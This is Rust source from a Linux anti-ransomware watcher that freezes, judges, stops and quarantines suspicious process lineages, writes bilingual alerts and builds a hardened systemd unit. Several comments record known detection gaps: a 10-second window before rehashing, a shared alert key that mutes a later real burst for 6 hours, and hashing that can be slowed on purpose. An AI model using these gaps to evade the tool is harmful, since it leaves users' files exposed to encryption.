    /// raccourci : un script réécrit en place après le jugement n'est pas rehaché avant la fin de la fenêtre (10 s) ;
    /// qui peut l'écrire a déjà la limite du script remplacé puis remis (`objet_rancon`).
    fn encore(&self, racine: u32, ecrivains: &[u32], maintenant: Instant) -> bool {
        self.racine == racine
            && maintenant < self.jusqu
            && crate::protection::normales::est_normale(&self.cle)
            && ecrivains.iter().all(|e| self.membres.iter().any(|m| m.pid == *e))
            && lignee_vue(racine) == self.membres
    }
}

/// Geler d'abord : `geler` fige la lignée, PUIS `juger` (qui voit le gel) calcule la clé (des hachages, jusqu'à 2 s chacun, qu'un
/// programme peut ralentir exprès, par FUSE) et dit si un choix « normal » la tait. Normale : `reprendre` défait le
/// gel, `None`. Sinon : l'objet et le gel, à poursuivre. Un calcul qui échoue rend un objet non lié, jamais normal :
/// la lignée n'est jamais reprise par erreur.
fn geler_puis_juger<G>(
    geler: impl FnOnce() -> G,
    juger: impl FnOnce(&G) -> (String, bool),
    reprendre: impl FnOnce(G),
) -> Option<(String, G)> {
    let gel = geler();
    let (objet, normale) = juger(&gel);
    if normale {
        reprendre(gel);
        return None;
    }
    Some((objet, gel))
}

/// Les arguments du processus `pid` (`/proc/<pid>/cmdline`, vides compris, à leur place) ; `None` : illisibles, pas de
/// l'UTF-8, ou plus de `CMDLINE_RANCON` octets (le script peut être au-delà).
fn arguments_bornes(pid: u32) -> Option<Vec<String>> {
    use std::io::Read;
    let mut octets = Vec::new();
    std::fs::File::open(format!("/proc/{pid}/cmdline"))
        .ok()?
        .take(CMDLINE_RANCON)
        .read_to_end(&mut octets)
        .ok()?;
    if octets.is_empty() || u64::try_from(octets.len()).ok()? >= CMDLINE_RANCON {
        return None;
    }
    let texte = String::from_utf8(octets).ok()?;
    Some(
        texte
            .strip_suffix('\0')
            .unwrap_or(&texte)
            .split('\0')
            .map(String::from)
            .collect(),
    )
}

/// La lignée d'un programme lancé (ses ancêtres, du plus vieux au plus jeune), chaque nom par `chasse::nom_montre` :
/// choisi par qui a lancé le programme, un faux « (PID 5) ( » cacherait sinon le reste de l'alerte à la porte MCP
/// (9e passe, R9-VUES-1).
pub(crate) fn lignee_montree(lignee: &[String]) -> String {
    lignee
        .iter()
        .map(|n| chasse::nom_montre(n))
        .collect::<Vec<_>>()
        .join(" → ")
}

/// L'alerte d'un rançongiciel attribué à un programme (quasi certain sans arrêt permis, ou rafale) : `nom_aff`, son nom
/// déjà passé par `chasse::nom_montre` (9e passe, R9-VUES-1), ou le sujet d'une lignée mêlée (`sujet_rancon`).
pub(crate) fn texte_rancongiciel(nom_aff: &str, s: &score::Signaux) -> String {
    trf!(
        "{nom_aff} a réécrit {} de vos fichiers dans {} dossiers, et leur contenu ne ressemble plus à leur format (chiffré). Coupez Internet et débranchez vos disques de sauvegarde, puis ouvrez Vanguard pour le bloquer.",
        "{nom_aff} rewrote {} of your files across {} folders, and their content no longer matches their format (encrypted). Cut the Internet and unplug your backup drives, then open Vanguard to block it.",
        s.reecrits,
        s.dossiers
    )
}

/// Qui a chiffré, dit dans l'alerte : la racine `nom_aff`, ou pour une lignée mêlée (`normales::objet_est_lignee`)
/// « un programme de sa lignée », suivi de la phrase qui dit pourquoi son choix « normal » ne la tait pas
/// (`note_lignee`). Sous le seul nom de la racine, l'alerte disait que l'outil déclaré normal chiffrait (relecture ES-1
/// passe 3, gel-7).
fn sujet_rancon(nom_aff: &str, lignee: bool) -> String {
    if lignee {
        trf!(
            "Un programme de la lignée de {nom_aff}",
            "A program in the lineage of {nom_aff}"
        )
    } else {
        nom_aff.to_string()
    }
}

/// La phrase ajoutée à l'alerte d'une lignée mêlée (vide sinon) : ses trois causes (`lignee_normale`).
fn note_lignee(nom_aff: &str, lignee: bool) -> String {
    if !lignee {
        return String::new();
    }
    trf!(
        " {nom_aff} est déclaré normal, mais ce choix ne vaut pas pour sa lignée : un autre programme y tourne, elle a plus de 32 processus, ou un programme qui a écrit les fichiers en est sorti ou a disparu.",
        " {nom_aff} is declared normal, but this choice does not cover its lineage: another program runs in it, it has more than 32 processes, or a program that wrote the files left it or disappeared."
    )
}

/// Quasi certain : gel + preuve + arrêt + quarantaine, si la protection active le permet ; sinon une alerte Grave avec
/// « Bloquer » proposé au prochain bilan. La lignée est gelée AVANT le calcul de sa clé (`geler_puis_juger`) : ce
/// calcul hache des fichiers qu'un rançongiciel peut rendre lents, il ne lui laisse plus de temps pour chiffrer. Un
/// choix « normal » qui tait toute la lignée (`lignee_normale`) la reprend aussitôt, noté au journal.
/// `ecrivains` : les processus de l'attribution qui ont écrit ; `permis` : la protection active agit seule
/// (`blocage::arret_automatique_programmes_permis`). Une lignée jugée normale et reprise n'est pas regelée pendant la
/// fenêtre (`LigneeTue`) tant qu'elle reste la même.
fn repondre_quasi_certain(
    groupe: u32,
    ecrivains: &[u32],
    s: &score::Signaux,
    etat: &mut Etat,
    debit: &mut Debit,
    permis: bool,
) {
    let (nom, chemin) = programme_du_groupe(groupe);
    if !permis {
        // Alerte Grave, « Bloquer » proposé au bilan ; jamais de gel ni d'arrêt sans la protection active.
        let (objet, normale) = lignee_normale(groupe, ecrivains, &[]);
        if normale {
            return;
        }
        let titre = tr!("Vanguard : rançongiciel possible", "Vanguard: possible ransomware");
        let (nom_aff, lignee) = (
            chasse::nom_montre(&nom),
            crate::protection::normales::objet_est_lignee(&objet),
        );
        let texte = texte_rancongiciel(&sujet_rancon(&nom_aff, lignee), s) + &note_lignee(&nom_aff, lignee);
        noter_rancon(debit, &format!("veilleur|rancongiciel|{objet}"), true, titre, &texte);
        return;
    }
    // Choisi par qui a lancé le programme : sans parenthèse ni guillemet à lui (9e passe, R9-VUES-1).
    let nom_aff = chasse::nom_montre(&nom);
    let detection = trf!(
        "rançongiciel quasi certain : {} fichiers chiffrés dans {} dossiers, un piège touché",
        "almost certain ransomware: {} files encrypted across {} folders, a decoy touched",
        s.reecrits,
        s.dossiers
    );
    let mut cible = reponse::Cible {
        racine: groupe,
        nom,
        chemin: chemin.clone(),
        fichier: chemin,
        detection: detection.clone(),
        // Posée une fois la lignée gelée et jugée, avant tout ce qui la lit (la preuve, l'arrêt, l'isolement).
        cle: String::new(),
        debut: None,
        inode: None,
    };
    if etat
        .lignee_tue
        .as_ref()
        .is_some_and(|t| t.encore(groupe, ecrivains, Instant::now()))
    {
        return;
    }
    // La lignée relue pendant le gel, quand elle est jugée normale : retenue ensuite pour ne pas la regeler.
    let mut vue = None;
    let Some((objet, gel)) = geler_puis_juger(
        || reponse::geler_lignee(&cible, || veille::lignee_de(groupe)),
        |gel| {
            let geles = gel.as_ref().map_or_else(|_| Vec::new(), reponse::Gel::pids);
            let juge = lignee_normale(groupe, ecrivains, &geles);
            if juge.1 {
                let cle = crate::protection::normales::cle_veilleur(&format!("rancongiciel|{}", juge.0));
                vue = Some((cle, lignee_vue(groupe)));
            }
            juge
        },
        |gel| match gel {
            Ok(gel) => {
                let non_repris = gel.reprendre();
                etat.pids_geles.extend(&non_repris);
                etat.pids_geles.sort_unstable();
                etat.pids_geles.dedup();
                noter_repris(groupe, &non_repris, debit);
            }
            Err(raison) => noter_non_gele(groupe, &raison.to_string(), debit),
        },
    ) else {
        // Une horloge au bout de sa plage (impossible) : rien n'est retenu, la lignée sera rejugée.
        let jusqu = Instant::now().checked_add(crate::protection::rancongiciel::fenetre::FENETRE);
        etat.lignee_tue = vue.zip(jusqu).map(|((cle, membres), jusqu)| LigneeTue {
            racine: groupe,
            cle,
            membres,
            jusqu,
        });
        return;
    };
    let cle = format!("veilleur|rancongiciel|{objet}");
    cible.cle.clone_from(&cle);
    let lignee = crate::protection::normales::objet_est_lignee(&objet);
    let (sujet, note) = (sujet_rancon(&nom_aff, lignee), note_lignee(&nom_aff, lignee));
    let gel = match gel {
        Ok(gel) => gel,
        Err(raison) => {
            let titre = tr!("Vanguard : rançongiciel possible", "Vanguard: possible ransomware");
            let texte = trf!(
                "Des fichiers sont chiffrés en rafale, mais Vanguard ne peut pas geler le programme ({raison}) : rien n'est arrêté tout seul. Coupez Internet et ouvrez Vanguard.{note}",
                "Files are being encrypted in a burst, but Vanguard cannot freeze the program ({raison}): nothing is stopped automatically. Cut the Internet and open Vanguard.{note}"
            );
            noter_rancon(debit, &cle, true, titre, &texte);
            return;
        }
    };
    // Défense R5 : l'ordinateur isolé du réseau entre le gel et l'arrêt, avec la protection active et l'accord.
    let (issue, isolement) = reponse::isoler_et_arreter(&cible, gel);
    let isolement = isolement.phrase().map_or_default(|p| format!(" {p}"));
    match issue {
        reponse::Issue::Arrete(_) => {
            etat.rancon_gels = etat.rancon_gels.saturating_add(1);
            etat.rancon_rafales = etat.rancon_rafales.saturating_add(1);
            let titre = tr!("Vanguard : rançongiciel arrêté", "Vanguard: ransomware stopped");
            let texte = trf!(
                "{sujet} chiffrait vos fichiers et a touché un fichier-piège. Vanguard l'a gelé, a relevé la preuve, puis l'a arrêté et mis en quarantaine. {} fichiers ont été touchés avant l'arrêt : la liste est dans « Ce que Vanguard a changé ».{note}{isolement}",
                "{sujet} was encrypting your files and touched a decoy file. Vanguard froze it, recorded the evidence, then stopped and quarantined it. {} files were touched before the stop: the list is in “What Vanguard changed”.{note}{isolement}",
                s.reecrits
            );
            // Toujours notifier un arrêt automatique, même si la clé a été dite normale avant.
            crate::reseau::surveillance::alerter_cle_toujours(
                crate::reseau::tableau::Genre::Rancongiciel,
                &cle,
                titre,
                &texte,
            );
        }
        reponse::Issue::Gele { raison, geles } => {
            // Ajoutés, pas remplacés : un second gel ne doit pas faire oublier le premier.
            etat.pids_geles.extend(geles);
            etat.pids_geles.sort_unstable();
            etat.pids_geles.dedup();
            let titre = tr!("Vanguard : rançongiciel gelé", "Vanguard: ransomware frozen");
            // Seul ce qui existe est proposé : aucun écran n'offre encore « Reprendre » ni « Arrêter » à part.
            let texte = trf!(
                "{sujet} est gelé, pas arrêté : {raison}. Si c'est vous : vanguard veilleur rancongiciel off le reprend (et coupe la surveillance des fichiers).{note}{isolement}",
                "{sujet} is frozen, not stopped: {raison}. If it was you: vanguard watcher ransomware off resumes it (and turns file watching off).{note}{isolement}"
            );
            // Toujours notifier un programme laissé gelé : jamais gelé en silence (`reponse`).
            crate::reseau::surveillance::alerter_cle_toujours(
                crate::reseau::tableau::Genre::Rancongiciel,
                &cle,
                titre,
                &texte,
            );
        }
        reponse::Issue::Refuse(raison) => {
            let titre = tr!("Vanguard : rançongiciel possible", "Vanguard: possible ransomware");
            let texte = trf!(
                "Des fichiers sont chiffrés en rafale, mais Vanguard ne peut pas geler le programme ({raison}) : rien n'est arrêté tout seul. Coupez Internet et ouvrez Vanguard.{note}",
                "Files are being encrypted in a burst, but Vanguard cannot freeze the program ({raison}): nothing is stopped automatically. Cut the Internet and open Vanguard.{note}"
            );
            noter_rancon(debit, &cle, true, titre, &texte);
        }
    }
}

/// Une lignée gelée puis reprise parce qu'un choix « normal » la tait : notée au journal des événements (geste
/// automatique du veilleur), pour qu'un silence voulu se relise ; une fois par lignée au débit du veilleur. Un membre
/// qui n'a pas pu être repris (`Gel::reprendre`) se note toujours, en échec, avec son numéro : il reste gelé
/// (`Etat::pids_geles`, que « vanguard veilleur rancongiciel off » reprend).
fn noter_repris(groupe: u32, non_repris: &[u32], debit: &mut Debit) {
    if non_repris.is_empty() {
        if !matches!(
            debit.decider(&format!("rancongiciel|repris|{groupe}"), false, maintenant()),
            Decision::Noter { .. }
        ) {
            return;
        }
        noter_geste(
            trf!(
                "rançongiciel déclaré normal : lignée {groupe} gelée le temps de lire sa clé, puis reprise",
                "ransomware declared normal: lineage {groupe} frozen while its key was read, then resumed"
            ),
            true,
        );
        return;
    }
    let pids = non_repris.iter().map(u32::to_string).collect::<Vec<_>>().join(", ");
    noter_geste(
        trf!(
            "rançongiciel déclaré normal : lignée {groupe} gelée le temps de lire sa clé, mais pas reprise en entier : {pids} restent peut-être gelés (vanguard veilleur rancongiciel off les reprend)",
            "ransomware declared normal: lineage {groupe} frozen while its key was read, but not fully resumed: {pids} may still be frozen (vanguard watcher ransomware off resumes them)"
        ),
        false,
    );
    // Jamais gelé en silence (`reponse`) : un programme déclaré normal laissé figé se dit et se notifie, toujours.
    crate::reseau::surveillance::alerter_cle_toujours(
        crate::reseau::tableau::Genre::Rancongiciel,
        &format!("veilleur|rancongiciel|non-repris|{groupe}"),
        tr!("Vanguard : programme resté gelé", "Vanguard: program left frozen"),
        &trf!(
            "Un programme déclaré normal a été gelé le temps de relire sa clé, mais Vanguard n'a pas pu tout reprendre : {pids} restent peut-être gelés. vanguard veilleur rancongiciel off les reprend (et coupe la surveillance des fichiers).",
            "A program declared normal was frozen while its key was read again, but Vanguard could not resume all of it: {pids} may still be frozen. vanguard watcher ransomware off resumes them (and turns file watching off)."
        ),
    );
}

/// Une lignée qu'un choix « normal » tait, mais que Vanguard n'a pas pu geler (`reponse::geler_lignee` : `raison`) :
/// sa clé a été lue sans gel ; noté au journal en échec (le gel n'a pas eu lieu), une fois par lignée au débit du
/// veilleur, sous sa propre clé (celle d'une reprise la tairait), sans rien dire de « reprise ».
fn noter_non_gele(groupe: u32, raison: &str, debit: &mut Debit) {
    if matches!(
        debit.decider(&format!("rancongiciel|non-gele|{groupe}"), false, maintenant()),
        Decision::Noter { .. }
    ) {
        noter_geste(
            trf!(
                "rançongiciel déclaré normal : lignée {groupe} non gelée ({raison}), clé lue sans gel",
                "ransomware declared normal: lineage {groupe} not frozen ({raison}), key read without a freeze"
            ),
            false,
        );
    }
}

/// Un geste automatique du veilleur au journal des événements.
fn noter_geste(quoi: String, reussi: bool) {
    use crate::modele::evenement::{Evenement, Genre, Source};
    crate::modele::journal::noter(Evenement::nouveau(
        Source::Veilleur,
        Genre::Action {
            quoi,
            reussi,
            automatique: true,
            blocage: None,
            annulable: None,
            commandes: Vec::new(),
        },
    ));
}

/// Suspect ou Grave sans attribution sûre : une alerte « non attribué », toujours sous la clé « rafale », qui ne se
/// déclare jamais normale (`normales::jamais_normale`). L'attribution n'a lieu qu'au quasi-certain
/// (`tour_rancon`) : aucune rafale n'arrive ici avec un programme désigné.
fn alerter_rafale(verdict: Verdict, s: &score::Signaux, debit: &mut Debit) {
    let grave = verdict >= Verdict::Grave;
    let texte = trf!(
        "Des fichiers sont chiffrés en rafale ({} dans {} dossiers), mais Vanguard ne sait pas quel programme le fait (non vérifié) : rien n'est arrêté tout seul. Coupez Internet et ouvrez Vanguard.",
        "Files are being encrypted in a burst ({} across {} folders), but Vanguard cannot tell which program is doing it (not verified): nothing is stopped automatically. Cut the Internet and open Vanguard.",
        s.reecrits,
        s.dossiers
    );
    let titre = tr!("Vanguard : rançongiciel possible", "Vanguard: possible ransomware");
    // raccourci : une seule clé pour toute rafale non attribuée : une première rafale notée (même d'un outil voulu)
    // fait que la suivante, une vraie rafale grave non attribuée comprise, n'est pas redite pendant 6 heures
    // (`Decision::Repete`, relecture ES-1 passe 4, P4-3). À lier la clé à ce qui distingue une rafale (dossiers
    // touchés, extensions) quand une rafale tue de cette façon sera rapportée ou au prochain lot du veilleur.
    noter_rancon(debit, "veilleur|rancongiciel|rafale", grave, titre, &texte);
}

/// Note une alerte de la veille des fichiers ; notifie si grave. Grave (un rançongiciel quasi certain non arrêté, une
/// rafale grave) : hors du débit du veilleur (`Debit::decider_rancon`), seulement pas redite pour la même clé dans les
/// 6 heures ; un programme du compte qui ferait d'abord monter le débit par d'autres alertes ne la tait plus (relecture
/// ES-1 passe 3, gel-3). Sinon au débit.
fn noter_rancon(debit: &mut Debit, cle: &str, grave: bool, titre: &str, texte: &str) {
    use crate::reseau::tableau::Genre;
    if crate::protection::normales::est_normale(cle) {
        return;
    }
    let decision = if grave {
        debit.decider_rancon(cle, maintenant())
    } else {
        debit.decider(cle, grave, maintenant())
    };
    match decision {
        Decision::Noter { notifier: true } => {
            crate::reseau::surveillance::alerter_cle(Genre::Rancongiciel, cle, titre, texte);
        }
        Decision::Noter { notifier: false } => {
            tableau::noter_alerte_cle(Genre::Rancongiciel, Some(cle), titre, texte);
        }
        Decision::Repete | Decision::Taire => {}
    }
}

/// Un événement vu : compté, puis jugé et noté selon le débit.
fn traiter(
    vu: Vu,
    etat: &mut Etat,
    debit: &mut Debit,
    serveurs: &ServeursDeCommande,
    fichiers: &mut crate::protection::sources::Fichiers,
) {
    let alerte = match vu {
        Vu::Perdus(n) => {
            etat.perdus = etat.perdus.saturating_add(u64::from(n));
            None
        }
        Vu::Prise(f) => {
            etat.prises = etat.prises.saturating_add(1);
            juger_prise(&f, serveurs)
        }
        Vu::Lance(l) => {
            etat.lancements = etat.lancements.saturating_add(1);
            match &l.lecture {
                Lecture::Complet(p) => {
                    etat.lus = etat.lus.saturating_add(1);
                    if p.chemin.is_none() {
                        etat.sans_programme = etat.sans_programme.saturating_add(1);
                    }
                }
                Lecture::NomSeul(_) => etat.noms_seuls = etat.noms_seuls.saturating_add(1),
                Lecture::NonLu => etat.non_lus = etat.non_lus.saturating_add(1),
                Lecture::Parti => {
                    etat.partis = etat.partis.saturating_add(1);
                    if etat.derniers_partis.len() >= DERNIERS_PARTIS {
                        etat.derniers_partis.remove(0);
                    }
                    etat.derniers_partis.push((l.pid, l.parent));
                }
            }
            // COM-AGT-007 : à part, il ne cache ni n'est caché par une autre alerte du même lancement.
            if let Some(a) = juger_agent_lu(&l) {
                noter(&a, etat, debit);
            }
            match juger_lance_avec(&l, fichiers) {
                Some(Juge::Certain(c, empreinte)) => {
                    repondre_certain(&l, c, empreinte.as_ref(), etat, debit);
                    return;
                }
                // Surveillé de près : son alerte passe avant celle des signes (elle dit pourquoi on la reçoit).
                Some(Juge::Alerte(a)) => surveille_de_pres(etat, debit, &l, fichiers).or(Some(a)),
                None => surveille_de_pres(etat, debit, &l, fichiers),
            }
        }
    };
    if let Some(a) = alerte {
        noter(&a, etat, debit);
    }
}

/// Une alerte du veilleur notée selon le débit : déclarée normale, répétée ou tue, sinon au journal du tableau de
/// bord, et notifiée si elle est grave.
fn noter(a: &Alerte, etat: &mut Etat, debit: &mut Debit) {
    let cle = crate::protection::normales::cle_veilleur(cle_des_normales(&a.cle));
    // Déclarée normale ici (« Ce que Vanguard a appris ») : ni notée ni notifiée, tant que le choix vaut. Lu
    // seulement quand le débit la laisserait passer : une alerte répétée mille fois ne relit pas mille fois la liste.
    let normale = || crate::protection::normales::est_normale(&cle);
    // Sauf une alerte d'agent à clé du débit à part (une par installeur lancé) : la normale est lue AVANT le débit,
    // sinon chaque lancement déclaré normal prendrait une place du journal et des notifications aux autres alertes.
    // Une lecture de la liste par lancement d'agent à juger, bornée par la rafale.
    if debit_a_part(&a.cle).is_some() && normale() {
        return;
    }
    let quand = maintenant();
    let rapprochee = a.cle.starts_with(RAPPROCHEE);
    match debit.decider(&cle_du_debit(&a.cle, quand), a.grave, quand) {
        Decision::Noter { .. } if normale() => {}
        // Surveillé de près : la notification dit `vanguard alerte <id>`, qui ouvre les gestes de la menace.
        Decision::Noter { notifier: true } if rapprochee => {
            crate::reseau::surveillance::alerter_cle_a_choisir(a.genre, &cle, &a.titre, &a.texte);
        }
        Decision::Noter { notifier: true } => {
            crate::reseau::surveillance::alerter_cle(a.genre, &cle, &a.titre, &a.texte);
        }
        Decision::Noter { notifier: false } => tableau::noter_alerte_cle(a.genre, Some(&cle), &a.titre, &a.texte),
        Decision::Repete => {}
        Decision::Taire => etat.tus = etat.tus.saturating_add(1),
    }
}

/// La clé sous laquelle une alerte se déclare normale : la sienne, sans ce qui ne compte que pour le débit
/// (`POUR_LE_DEBIT`, dans une alerte d'agent seulement).
fn cle_des_normales(cle: &str) -> &str {
    debit_a_part(cle).map_or(cle, |(c, _)| c)
}

/// Une clé d'alerte d'agent (`AGENT`) coupée au marqueur du débit : (clé des normales, part du débit). Une autre
/// alerte garde sa clé entière : un chemin ou un nom choisi par le processus (« /tmp/outil|@x ») n'est jamais coupé.
fn debit_a_part(cle: &str) -> Option<(&str, &str)> {
    cle.starts_with(AGENT).then(|| cle.split_once(POUR_LE_DEBIT)).flatten()
}

/// Le début de la clé d'une alerte de surveillance rapprochée (`blocage::surveiller::alerte`).
const RAPPROCHEE: &str = "rapprochee|";

/// La clé sous laquelle le débit compte une alerte : la sienne, et pour un programme surveillé de près l'heure en
/// plus (`maintenant` en secondes) : relancé en boucle, il fait une alerte par heure au plus, pas une par lancement ni
/// une seule pour six heures.
fn cle_du_debit(cle: &str, maintenant: i64) -> String {
    if cle.starts_with(RAPPROCHEE) {
        format!("{cle}|{}", maintenant.checked_div(3600).unwrap_or(0))
    } else {
        cle.to_string()
    }
}

fn noyau_trop_ancien(release: &str) -> String {
    trf!(
        "Linux {} : le veilleur demande Linux 6.6 ou plus récent, le premier qui ouvre le connecteur de processus aux comptes ordinaires. Rien n'est installé.",
        "Linux {}: the watcher needs Linux 6.6 or later, the first to open the process connector to ordinary accounts. Nothing is installed.",
        crate::ui::affichable(release)
    )
}

// ───────────────────────────── L'unité ─────────────────────────────

const MARQUE_FR: &str = "# Posé par Vanguard (vanguard veilleur on)";
const MARQUE_EN: &str = "# Placed by Vanguard (vanguard watcher on)";

pub(crate) fn fichier_unite() -> PathBuf {
    crate::socle::maison().join(".config/systemd/user").join(UNITE)
}

/// Le texte de l'unité, dans la langue demandée. Le chemin entre guillemets (un dossier personnel peut contenir une
/// espace), « % » doublé (spécificateurs de systemd), comme la surveillance.
pub(crate) fn unite_dans(exe: &str, anglais: bool) -> String {
    let exe = format!("\"{}\"", exe.replace('%', "%%").replace('"', "\\\""));
    // Le durcissement : ce qui garde l'accusé du connecteur dans une unité de l'utilisateur (mesuré une option à la
    // fois puis toutes ensemble). Sans Nice : plus le veilleur est servi tard, plus un programme bref part avant
    // d'être lu.
    let durcissement = "Restart=on-failure\nRestartSec=30s\n";
    // Le filtre d'appels système permet fanotify (le temps réel des fichiers) : sans lui, le noyau tue le veilleur
    // entier au premier appel (SIGSYS). Pas de SystemCallErrorNumber : un appel oublié du filtre doit se voir (arrêt
    // et journal), pas échouer en silence.
    let limites = format!(
        "RestartPreventExitStatus=77\nCPUQuota=20%\nMemoryMax=128M\nTasksMax=16\nUMask=0077\n\
         NoNewPrivileges=yes\nLockPersonality=yes\nMemoryDenyWriteExecute=yes\nRestrictRealtime=yes\n\
         RestrictSUIDSGID=yes\nRestrictNamespaces=yes\nSystemCallArchitectures=native\n\
         SystemCallFilter={}\nRestrictAddressFamilies=AF_UNIX AF_NETLINK\n",
        super::fanotify::FILTRE_APPELS
    );
    if anglais {
        format!(
            "{MARQUE_EN};\n# “vanguard watcher off” removes it.\n[Unit]\nDescription=Vanguard: watcher (stops known malware, with consent)\nStartLimitIntervalSec=1h\nStartLimitBurst=5\n\n[Service]\nType=simple\nExecStart={exe} veilleur --servir\n# One tokio worker: one per core would exceed TasksMax.\nEnvironment=TOKIO_WORKER_THREADS=1\n# The language of this unit, for its state and notifications.\nEnvironment=VANGUARD_LANG=en\n{durcissement}# 77: kernel too old or kernel refusal; a restart changes nothing.\n{limites}# No ProtectSystem, ProtectHome, PrivateTmp, ReadOnlyPaths,\n# ReadWritePaths, ProtectKernel*, ProtectControlGroups, PrivateDevices\n# or PrivateUsers: in a user unit, they create a user namespace where\n# the kernel ignores the connector subscription (measured: no ack).\n# No Nice: the later the watcher runs, the more a brief program is gone\n# before it is read.\n\n[Install]\nWantedBy=default.target\n"
        )
    } else {
        format!(
            "{MARQUE_FR} ;\n# « vanguard veilleur off » le retire.\n[Unit]\nDescription=Vanguard : veilleur (arrête le malware connu, sur accord)\nStartLimitIntervalSec=1h\nStartLimitBurst=5\n\n[Service]\nType=simple\nExecStart={exe} veilleur --servir\n# Un seul fil de travail pour tokio : un par cœur dépasserait TasksMax.\nEnvironment=TOKIO_WORKER_THREADS=1\n# La langue de cette unité, pour son état et ses notifications.\nEnvironment=VANGUARD_LANG=fr\n{durcissement}# 77 : noyau trop ancien ou refus du noyau ; relancer n'y change rien.\n{limites}# Ni ProtectSystem, ProtectHome, PrivateTmp, ReadOnlyPaths,\n# ReadWritePaths, ProtectKernel*, ProtectControlGroups, PrivateDevices\n# ni PrivateUsers : dans une unité de l'utilisateur, ils créent un\n# espace de noms d'utilisateur où le noyau ignore l'abonnement au\n# connecteur (mesuré : plus d'accusé).\n# Pas de Nice : plus le veilleur est servi tard, plus un programme bref\n# part avant d'être lu.\n\n[Install]\nWantedBy=default.target\n"
        )
    }
}

fn unite(exe: &str) -> String {
    unite_dans(exe, crate::langue::anglais())
}

/// L'unité telle que « on » la pose, pour les essais d'autres modules (la désinstallation la reconnaît).
#[cfg(test)]
pub(crate) fn unite_d_essai(exe: &str, anglais: bool) -> String {
    unite_dans(exe, anglais)
}

/// Est-ce l'unité de Vanguard ? Sa première ligne est notre marque, dans l'une ou l'autre langue : une unité du même
/// nom posée par quelqu'un d'autre n'est jamais effacée.
pub(crate) fn notre_unite(texte: &str) -> bool {
    texte
        .lines()
        .next()
        .is_some_and(|l| l.starts_with(MARQUE_FR) || l.starts_with(MARQUE_EN))
}

/// Le programme que l'unité lancera : la copie locale si Vanguard tourne depuis la clé (`surveillance::executable`
/// la fait, mais seulement après l'accord). La clé du lancement compte même retirée : son chemin mort n'est jamais
/// prévu.
fn exe_prevu() -> Option<String> {
    let exe = crate::protection::cle::exe_d_origine()?;
    if crate::protection::cle::programme_ephemere(&exe) {
        return Some(crate::mise_a_jour::copie_de_cet_ordinateur().display().to_string());
    }
    Some(exe.display().to_string())
}

fn explication() -> &'static str {
    tr!(
        "Le veilleur voit chaque programme lancé sur cet ordinateur, de tous les comptes, même s'il ne vit que quelques millisecondes, et chaque connexion TCP ou UDP au moment où elle se ferme. Il les juge comme le bilan (outil offensif connu, commande qui télécharge ou cache ce qu'elle lance) et contre les serveurs de commande de botnets déjà téléchargés par la surveillance ou le bilan. Il n'envoie rien, et garde les alertes au tableau de bord (vanguard tableau-de-bord). Après l'allumage, il vous propose d'arrêter tout seul un malware connu de votre compte à son lancement, puis de surveiller vos dossiers personnels contre les rançongiciels : deux accords à part, qui n'arrêtent rien sans la protection active. Il examine aussi chaque fichier posé dans Téléchargements, le Bureau, ~/.local/bin ou ~/.config/autostart (pas leurs sous-dossiers) avec le moteur de Vanguard : un fichier reconnu à coup sûr va en quarantaine (annulable) seulement si la protection active le permet ; sinon une alerte. Un programme malveillant de votre compte peut l'éteindre : il ne remplace pas vos mises à jour ni votre sauvegarde. Un programme parti avant d'être lu est compté tel quel, jamais jugé sain ; le programme d'une connexion fermée n'est pas connu (le noyau ne le donne pas). Il tourne pendant votre session ouverte, sans droits d'administrateur ni code chargé dans le noyau.",
        "The watcher sees each program started on this computer, from every account, even one that lives only a few milliseconds, and each TCP or UDP connection as it closes. It judges them as the check does (known offensive tool, command that downloads or hides what it runs) and against the botnet command servers already downloaded by the monitoring or the check. It sends nothing, and keeps the alerts on the dashboard (vanguard dashboard). After it is turned on, it offers to stop known malware of your account by itself as it starts, then to watch your personal folders against ransomware: two separate consents, which stop nothing without active protection. It also scans each file placed in Downloads, the Desktop, ~/.local/bin or ~/.config/autostart (not their subfolders) with Vanguard's engine: a file recognized for certain goes to quarantine (reversible) only if active protection allows it; otherwise an alert. A malicious program in your account can switch it off: it does not replace your updates or your backup. A program gone before it could be read is counted as such, never judged safe; the program of a closed connection is not known (the kernel does not give it). It runs while your session is open, without administrator rights or code loaded into the kernel."
    )
}

/// Décidé : l'allumage dit en une ligne, juste avant la question, que cet accord couvre aussi les fichiers des
/// dossiers à risque (le temps réel des fichiers), sans second accord.
fn aussi_les_fichiers() -> &'static str {
    tr!(
        "  Il surveille aussi les fichiers des dossiers à risque : un seul accord.",
        "  It also watches the files of risky folders: one consent for both."
    )
}

/// Allume le veilleur, sur accord. `false` : rien n'est allumé, pour une autre raison qu'un « n » de la personne (un
/// refus de pose, une copie impossible, un allumage manqué).
fn allumer() -> bool {
    if root() {
        trp!(
            "  ✖ En root, rien n'est posé : le veilleur se pose pour votre compte. Relancez sans sudo.",
            "  ✖ As root, nothing is set up: the watcher is set up for your account. Run it again without sudo."
        );
        return false;
    }
    if let Some(r) = release_du_noyau()
        && noyau_suffisant(&r) == Some(false)
    {
        trp!("  ✖ {}", "  ✖ {}", noyau_trop_ancien(&r));
        return false;
    }
    // L'essai sur le vrai noyau, 2 secondes au plus : ce qui ne s'ouvre pas ici ne s'ouvrira pas dans l'unité. Un
    // Ctrl-C pendant l'essai laisse partir le désabonnement ; l'action d'avant revient ensuite, pour la question.
    ARRET.store(false, Ordering::SeqCst);
    let avant = ecouter_les_signaux();
    let essai = Veilleur::ouvrir().map(drop);
    remettre_les_signaux(&avant);
    let interrompu = ARRET.swap(false, Ordering::SeqCst);
    if let Err(refus) = essai {
        trp!("  ✖ {}", "  ✖ {}", refus.raison());
        return false;
    }
    if interrompu {
        trp!("  ✖ {}", "  ✖ {}", Refus::Arrete.raison());
        return false;
    }
    if crate::machine::linux::natif::unite_activee(UNITE, true).is_none() {
        trp!(
            "  ✖ systemd de l'utilisateur introuvable : le veilleur est un de ses services. Rien n'est installé.",
            "  ✖ User systemd not found: the watcher is one of its services. Nothing is installed."
        );
        return false;
    }
    let Some(exe) = exe_prevu().filter(|e| !e.contains(['\n', '\r'])) else {
        trp!(
            "  ✖ Le chemin de Vanguard ne se lit pas : rien n'est installé.",
            "  ✖ Vanguard's path cannot be read: nothing is installed."
        );
        return false;
    };
    let chemin = fichier_unite();
    if let Err(raison) = place_libre(std::fs::read(&chemin)) {
        trp!("  ✖ {}", "  ✖ {}", raison);
        return false;
    }
    let texte = unite(&exe);
    afficher_aligne("  ", explication(), 2, "");
    println!();
    trp!(
        "  Voici l'unité qui sera posée : {}",
        "  Here is the unit that will be set up: {}",
        crate::ui::chemin_affichable(&chemin)
    );
